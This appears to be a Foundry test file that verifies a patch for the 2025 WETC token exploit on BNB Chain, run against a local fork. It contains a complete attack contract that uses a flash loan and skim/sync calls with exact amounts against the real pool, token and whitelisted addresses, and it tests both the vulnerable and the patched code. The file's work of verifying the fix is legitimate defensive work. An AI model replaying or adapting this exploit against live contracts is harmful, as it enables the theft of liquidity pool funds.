// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the WETC exploit (BSC, July 2025).
//
// The fix (patch/fix.diff): WETC._transfer returns right after the whitelisted
// super._transfer, instead of falling through into the buy/sell path and moving the
// tokens a second time. The patched runtime in patch/runtime/<address>.hex is the patched
// source (patch/src/contracts/WETC.sol) compiled with the on-chain contract's exact
// compiler settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is
// the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2025-07-WETC_Token_exp --match-path test/WETC_Token_patch.sol -vv

interface IERC20P {
    function transfer(address to, uint256 value) external returns (bool);
    function balanceOf(address) external view returns (uint256);
}

interface IWETCP is IERC20P {
    function whiteAddress(address) external view returns (uint256);
    function pairAddress() external view returns (address);
}

interface IPancakeV3PoolP {
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
}

interface IPancakePairP {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
    function skim(address to) external;
    function sync() external;
    function getReserves() external view returns (uint112, uint112, uint32);
}

address constant PAIR = 0x8e2cc521b12dEBA9A20EdeA829c6493410dAD0E3;
address constant V3_POOL = 0x92b7807bF19b7DDdf89b706143896d05228f3121;
address constant WETC_TOKEN = 0xE7f12B72bfD6E83c237318b89512B418e7f6d7A7;
address constant USDT = 0x55d398326f99059fF775485246999027B3197955;
address constant WHITELISTED = 0xB213171c9a803997B44842d0361e742e1E6691fc;

/// The DeFiHackLabs attack from test/WETC_Token_exp.sol (same constants, same calls),
/// moved into its own contract so it can run against both versions.
contract WETCPatchAttacker {
    uint256 constant borrowAmount = 1000000000000000000000000;

    function run() external {
        IPancakeV3PoolP(V3_POOL).flash(address(this), borrowAmount, 0, "");
    }

    function pancakeV3FlashCallback(uint256 fee0, uint256, bytes memory) public {
        IPancakePairP(PAIR).swap(1000, 6994607918395778704138079, address(this), "0x00");

        IERC20P(WETC_TOKEN).transfer(PAIR, 3533285263192068394666304);
        IPancakePairP(PAIR).skim(WHITELISTED);
        IPancakePairP(PAIR).sync();

        IERC20P(WETC_TOKEN).transfer(PAIR, 27354466553745045636126);
        IPancakePairP(PAIR).skim(WHITELISTED);
        IPancakePairP(PAIR).sync();

        IERC20P(USDT).transfer(PAIR, 10000);
        IERC20P(WETC_TOKEN).transfer(PAIR, 3433968188649965263835649);

        IPancakePairP(PAIR).swap(351495403570120114936199, 0, address(this), "");

        IERC20P(USDT).transfer(V3_POOL, borrowAmount + fee0);
    }

    function pancakeCall(address, uint256, uint256, bytes calldata) public {
        IERC20P(USDT).transfer(PAIR, 250000000000000000002000);
    }
}

contract WETCTokenPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xe7f12b72bfd6e83c237318b89512b418e7f6d7a7.hex";
    IWETCP constant WETC = IWETCP(WETC_TOKEN);

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 54333337);
        vm.label(WETC_TOKEN, "WETC");
        vm.label(PAIR, "USDT/WETC pair");
        vm.label(WHITELISTED, "whitelisted skim recipient");
    }

    function _applyPatch() internal {
        vm.etch(WETC_TOKEN, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original code, skim() to the whitelisted address debits the pair
    /// twice, sync() crushes the WETC reserve and the dump swap drains the pool's USDT.
    function test_vulnerable_skimSyncDrainsPool() public {
        assertEq(WETC.whiteAddress(WHITELISTED), 1, "skim recipient is whitelisted");
        uint256 pairUsdtBefore = IERC20P(USDT).balanceOf(PAIR);
        WETCPatchAttacker attacker = new WETCPatchAttacker();
        attacker.run();
        uint256 profit = IERC20P(USDT).balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker USDT profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: pair USDT before", pairUsdtBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair USDT after", IERC20P(USDT).balanceOf(PAIR), 18);
        assertGt(profit, 100_000 ether, "vulnerable WETC lets the attacker take > 100k USDT");
    }

    /// The patched contract: the same attack reverts with Pancake: K and the pool keeps
    /// its USDT and WETC reserves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        (uint112 r0, uint112 r1,) = IPancakePairP(PAIR).getReserves();
        uint256 pairUsdtBefore = IERC20P(USDT).balanceOf(PAIR);
        uint256 pairWetcBefore = WETC.balanceOf(PAIR);
        WETCPatchAttacker attacker = new WETCPatchAttacker();

        vm.expectRevert(bytes("Pancake: K"));
        attacker.run();

        (uint112 a0, uint112 a1,) = IPancakePairP(PAIR).getReserves();
        emit log_named_decimal_uint("patched: attacker USDT", IERC20P(USDT).balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: pair USDT reserve", a0, 18);
        emit log_named_decimal_uint("patched: pair WETC reserve", a1, 18);
        assertEq(IERC20P(USDT).balanceOf(address(attacker)), 0, "attacker gains nothing");
        assertEq(IERC20P(USDT).balanceOf(PAIR), pairUsdtBefore, "pair keeps its USDT");
        assertEq(WETC.balanceOf(PAIR), pairWetcBefore, "pair keeps its WETC");
        assertEq(a0, r0, "USDT reserve unchanged");
        assertEq(a1, r1, "WETC reserve unchanged");
    }

    /// The patch keeps WETC working: skim() to the whitelisted address removes exactly the
    /// excess (the pair's balance equals its reserve again and sync() changes nothing), the
    /// whitelisted holder is debited once, and ordinary transfers are unchanged.
    function test_patched_whitelistedTransferMovesAmountOnce() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        deal(WETC_TOKEN, alice, 1_000 ether);

        // Donate WETC to the pair (a taxed "sell"), then skim the excess to the whitelisted address.
        (, uint112 reserveWetc,) = IPancakePairP(PAIR).getReserves();
        vm.prank(alice);
        WETC.transfer(PAIR, 1_000 ether);
        uint256 excess = WETC.balanceOf(PAIR) - reserveWetc;
        assertGt(excess, 0, "donation left an excess in the pair");
        uint256 wlBefore = WETC.balanceOf(WHITELISTED);
        IPancakePairP(PAIR).skim(WHITELISTED);
        assertEq(WETC.balanceOf(WHITELISTED), wlBefore + excess, "recipient gets the whole excess");
        assertEq(WETC.balanceOf(PAIR), reserveWetc, "pair debited exactly once: balance == reserve");
        IPancakePairP(PAIR).sync();
        (, uint112 afterSync,) = IPancakePairP(PAIR).getReserves();
        assertEq(afterSync, reserveWetc, "sync() has nothing to write");
        emit log_named_decimal_uint("patched: skim excess delivered", excess, 18);

        // A transfer from the whitelisted holder moves the amount once.
        uint256 wlBal = WETC.balanceOf(WHITELISTED);
        vm.prank(WHITELISTED);
        WETC.transfer(bob, 100 ether);
        assertEq(WETC.balanceOf(bob), 100 ether, "bob receives the amount");
        assertEq(WETC.balanceOf(WHITELISTED), wlBal - 100 ether, "sender debited once");

        // An ordinary (non-whitelisted) transfer is untouched.
        vm.prank(bob);
        WETC.transfer(alice, 40 ether);
        assertEq(WETC.balanceOf(alice), 40 ether, "plain transfer unchanged");
        assertEq(WETC.balanceOf(bob), 60 ether);
    }
}
